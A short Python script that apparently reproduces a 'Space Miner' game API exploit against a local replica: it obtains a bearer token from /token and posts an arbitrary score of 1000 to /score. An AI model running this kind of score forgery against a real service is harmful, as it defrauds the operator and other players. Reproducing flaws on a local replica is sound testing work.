#!/usr/bin/env python3
"""Reproduce the Space Miner API exploit against the local replica."""
import requests

BASE = "http://localhost:11500"

tok = requests.get(BASE + "/token", timeout=10)
tok.raise_for_status()
token = tok.json()["token"]
r = requests.post(
    BASE + "/score",
    headers={"Authorization": "Bearer " + token},
    data={"score": 1000},
    timeout=10,
)
print(r.text)
